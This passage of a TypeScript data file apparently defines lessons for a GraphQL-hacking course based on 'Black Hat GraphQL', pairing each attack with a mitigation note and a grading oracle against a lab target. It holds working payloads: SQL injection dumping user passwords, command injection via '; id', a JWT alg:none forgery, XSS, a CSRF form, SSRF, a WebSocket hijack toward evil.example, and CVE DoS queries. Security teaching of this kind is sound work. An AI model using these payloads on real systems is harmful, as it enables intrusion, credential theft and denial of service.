  mkAtom({ id: "c6-typebypass", lessonId: "C6", skillNodeId: "sn-gql-disclose", kind: "technique", title: "__type introspection bypass", chapter: 6, listingRef: "Ch.6", exact: "{ __type(name: \"Paste\") { fields { name } } }", explainer: "Even when __schema is blocked, a server may still answer __type, leaking fields one type at a time.", difficulty: "intermediate", state: "available", xp: 45, srs: true, mitigation: "Block all introspection meta-fields (__type and __schema), not just one.", ethics: false }),
  mkAtom({ id: "c6-clairvoyance", lessonId: "C6", skillNodeId: "sn-gql-disclose", kind: "codeListing", title: "Clairvoyance schema brute-force", chapter: 6, listingRef: "clairvoyance.sh", exact: "clairvoyance -o schema.json -w wordlist.txt http://172.16.10.50:5013/graphql", explainer: "Abuses field-suggestion (edit-distance) error hints plus a wordlist to rebuild a schema with introspection disabled.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "Disable field suggestions; alert on bursts of near-miss field names.", ethics: true, oracle: { mode: "assertion", match: "set_equality", field: "recovered_types", expected: ["Paste", "Owner", "User"], normalize: ["sort", "unique"], threshold: { min_true_positives: 3, max_false_positives: 1 } } }),
  mkAtom({ id: "c6-errors", lessonId: "C6", skillNodeId: "sn-gql-disclose", kind: "technique", title: "Verbose error / stack-trace leak", chapter: 6, listingRef: "Ch.6", exact: "{ pastes(unknownArg: 1) { id } }", explainer: "Malformed queries trigger verbose errors and stack traces that reveal types, paths, and internals.", difficulty: "beginner", state: "available", xp: 30, srs: true, mitigation: "Return generic errors in production; strip stack traces and type hints.", ethics: false }),
  // ── C7 ──
  mkAtom({ id: "c7-jwtnone", lessonId: "C7", skillNodeId: "sn-gql-authz", kind: "codeListing", title: "Forge admin JWT (alg:none)", chapter: 7, listingRef: "forge_jwt.py", exact: "base64url({\"alg\":\"none\"}) + '.' + base64url({role:'admin'}) + '.'", explainer: "A server honoring alg:none accepts an unsigned, attacker-edited payload — flip the role to admin and drop the signature.", difficulty: "advanced", state: "available", xp: 95, srs: false, mitigation: "Pin the verification algorithm to an allowlist; never accept alg:none.", ethics: true, oracle: { mode: "flag", flagHash: "sha256:dvga_admin_jwt_forged" } }),
  mkAtom({ id: "c7-crackql", lessonId: "C7", skillNodeId: "sn-gql-authz", kind: "toolInvocation", title: "CrackQL alias-batched brute-force", chapter: 7, listingRef: "crackql.sh", exact: "crackql -t http://172.16.10.50:5013/graphql -q login.graphql -i creds.csv", explainer: "Packs many credential guesses into one aliased mutation, defeating naive per-request rate limits.", difficulty: "advanced", state: "available", xp: 80, srs: false, mitigation: "Count aliased login attempts toward rate limits; add account lockout/MFA.", ethics: true }),
  mkAtom({ id: "c7-idor", lessonId: "C7", skillNodeId: "sn-gql-authz", kind: "technique", title: "IDOR on object id", chapter: 7, listingRef: "Ch.7", exact: "{ paste(id: 2) { title content owner { name } } }", explainer: "Iterating object ids returns objects the caller shouldn't see when resolvers don't authorize per-object.", difficulty: "intermediate", state: "available", xp: 50, srs: true, mitigation: "Authorize every object access against the caller's identity (no IDOR).", ethics: true }),
  mkAtom({ id: "c7-xff", lessonId: "C7", skillNodeId: "sn-gql-authz", kind: "technique", title: "X-Forwarded-For trust spoof", chapter: 7, listingRef: "Ch.7", exact: "curl -H 'X-Forwarded-For: 127.0.0.1' http://172.16.10.50:5013/graphql", explainer: "Apps that trust client-supplied X-Forwarded-For can be tricked into treating the request as a privileged internal source.", difficulty: "intermediate", state: "available", xp: 45, srs: true, mitigation: "Never trust client-set X-Forwarded-For; derive client IP at the trusted proxy only.", ethics: true }),
  // ── C8 ──
  mkAtom({ id: "c8-sqli", lessonId: "C8", skillNodeId: "sn-gql-inject", kind: "technique", title: "SQLi in filter argument", chapter: 8, listingRef: "sqli.graphql", exact: "pastes(filter: \"x' UNION SELECT username,password FROM users-- -\")", explainer: "A filter argument concatenated into SQL is vulnerable to error/union/blind injection just like any REST param.", difficulty: "advanced", state: "available", xp: 80, srs: true, mitigation: "Use parameterized queries; never build SQL by string concatenation.", ethics: true }),
  mkAtom({ id: "c8-sqlmap", lessonId: "C8", skillNodeId: "sn-gql-inject", kind: "codeListing", title: "SQLmap GraphQL extraction", chapter: 8, listingRef: "sqlmap.sh", exact: "sqlmap -u http://172.16.10.50:5013/graphql --data='{\"query\":\"...filter...\"}' --dump", explainer: "Hand the vulnerable GraphQL POST to SQLmap to enumerate and dump the database automatically.", difficulty: "advanced", state: "available", xp: 100, srs: false, mitigation: "Parameterize SQL; alert on SQL keywords inside GraphQL arguments.", ethics: true, oracle: { mode: "flag", flagHash: "sha256:dvga_sqli_users_dumped" } }),
  mkAtom({ id: "c8-cmdi", lessonId: "C8", skillNodeId: "sn-gql-inject", kind: "technique", title: "OS command injection (systemDebug)", chapter: 8, listingRef: "Ch.8", exact: "{ systemDebug(arg: \"; id\") }", explainer: "The systemDebug field shells out, so injecting shell metacharacters runs arbitrary OS commands; Commix automates it.", difficulty: "advanced", state: "available", xp: 85, srs: true, mitigation: "Remove shell sinks; never pass arguments to a shell; allowlist inputs.", ethics: true }),
  mkAtom({ id: "c8-xss", lessonId: "C8", skillNodeId: "sn-gql-inject", kind: "technique", title: "Stored XSS via paste content", chapter: 8, listingRef: "Ch.8", exact: "mutation { createPaste(title: \"x\", content: \"<script>alert(1)</script>\", public: true) { paste { id } } }", explainer: "Paste content rendered into HTML without escaping yields reflected/stored/DOM XSS against viewers.", difficulty: "intermediate", state: "available", xp: 60, srs: true, mitigation: "Contextually output-encode all user content; apply a CSP.", ethics: true }),
  // ── C9 ──
  mkAtom({ id: "c9-csrf", lessonId: "C9", skillNodeId: "sn-gql-forge", kind: "codeListing", title: "Auto-submit CSRF PoC", chapter: 9, listingRef: "csrf.html", exact: "<form action=\"/graphql\" method=\"POST\" enctype=\"text/plain\">...createPaste...</form><script>forms[0].submit()</script>", explainer: "A GET-able or simple-content-type mutation can be forged by an auto-submitting form in the victim's browser.", difficulty: "intermediate", state: "available", xp: 70, srs: false, mitigation: "Require CSRF tokens or JSON-only mutations; reject text/plain GraphQL.", ethics: true }),
  mkAtom({ id: "c9-ssrf", lessonId: "C9", skillNodeId: "sn-gql-forge", kind: "toolInvocation", title: "SSRF via importPaste + Netcat", chapter: 9, listingRef: "ssrf-probe.sh", exact: "mutation { importPaste(host: \"172.16.10.99\", port: 8000, path: \"/\", scheme: \"http\") { result } }", explainer: "importPaste fetches an attacker-chosen URL server-side; a Netcat listener callback proves the SSRF.", difficulty: "advanced", state: "available", xp: 85, srs: false, mitigation: "Allowlist importPaste destinations; block internal/link-local egress.", ethics: true, oracle: { mode: "flag", flagHash: "sha256:dvga_importpaste_ssrf" } }),
  mkAtom({ id: "c9-cswsh", lessonId: "C9", skillNodeId: "sn-gql-forge", kind: "technique", title: "CSWSH Origin bypass + subscription exfil", chapter: 9, listingRef: "Ch.9", exact: "ws://172.16.10.50:5013/subscriptions  (Origin: evil.example)", explainer: "A subscription WebSocket that doesn't validate Origin can be hijacked cross-site to stream data to the attacker.", difficulty: "advanced", state: "available", xp: 75, srs: true, mitigation: "Validate the WebSocket Origin header on subscription upgrades.", ethics: true }),
  // ── C10 ──
  mkAtom({ id: "c10-agoo", lessonId: "C10", skillNodeId: "sn-gql-cve", kind: "codeListing", title: "Agoo circular fragments (CVE-2022-30288)", chapter: 10, listingRef: "agoo-cve.graphql", exact: "query { ...A } fragment A on Query { ...B } fragment B on Query { ...A }", explainer: "Self-referential fragments recurse without bound on the unpatched Agoo engine, causing a DoS.", difficulty: "advanced", state: "available", xp: 90, srs: false, mitigation: "Patch Agoo; enforce a fragment/depth limit that rejects cycles before execution.", ethics: true }),
  mkAtom({ id: "c10-skywalking", lessonId: "C10", skillNodeId: "sn-gql-cve", kind: "codeListing", title: "SkyWalking GraphQL SQLi (CVE-2020-9483)", chapter: 10, listingRef: "skywalking-cve.sh", exact: "sqlmap -u http://172.16.10.50:5013/graphql --data='{\"query\":\"{ getValues(metric:{id:\\\"*\\\"}){ values{ value }}}\"}' --dump", explainer: "A metric id passed straight into SQL made SkyWalking's GraphQL injectable; reproduce on the unpatched clone, confirm the patched one rejects it.", difficulty: "advanced", state: "available", xp: 100, srs: false, mitigation: "Upgrade SkyWalking; parameterize the metric query and pin dependencies.", ethics: true, oracle: { mode: "assertion", match: "canonical_hash", field: "unpatched_dumped", expected: ["true"], normalize: ["lower"], threshold: { min_true_positives: 1, max_false_positives: 0 } } }),
  mkAtom({ id: "c10-playground", lessonId: "C10", skillNodeId: "sn-gql-cve", kind: "technique", title: "GraphQL Playground XSS (CVE-2021-41249)", chapter: 10, listingRef: "Ch.10", exact: "?query=<img src=x onerror=alert(1)>", explainer: "A reflected parameter in GraphQL Playground rendered unescaped, yielding XSS against console users.", difficulty: "intermediate", state: "available", xp: 55, srs: true, mitigation: "Upgrade Playground; output-encode reflected params and apply a CSP.", ethics: true }),
];

type MkAtomArgs = {
  id: string; lessonId: string; skillNodeId: string; kind: Atom["kind"]; title: string;
  chapter: number; listingRef?: string; exact: string; explainer: string;
  difficulty: Atom["difficulty"]; state: Atom["state"]; xp: number; srs: boolean;
  mitigation?: string; ethics?: boolean; oracle?: Atom["oracleSpec"]; triple?: Atom["triple"];
};

function mkAtom(a: MkAtomArgs): Atom {
  const offensive = a.kind === "technique" || a.kind === "toolInvocation" || a.kind === "codeListing";
  return {
    id: a.id,
    lessonId: a.lessonId,
    skillNodeId: a.skillNodeId,
    kind: a.kind,
    title: a.title,
    sourceCitation: { bookSlug: "black-hat-graphql", chapter: a.chapter, listingRef: a.listingRef },
    exactArtifact: a.exact,
    oracleSpec: a.oracle ?? null,
    explainer: a.explainer,
    mitigationNote: a.mitigation ?? (offensive ? "Carries a required detection/mitigation note in the Defend beat." : undefined),
    ethicsGateFlag: a.ethics ?? false,
    tierUnlockFlag: false,
    toolVerbatim: true,
    gradeOnly: a.oracle ? "deterministic" : "rubric_only",
    srsEligible: a.srs,
    difficulty: a.difficulty,
    state: a.state,
    xp: a.xp,
    triple: a.triple,
  };
}
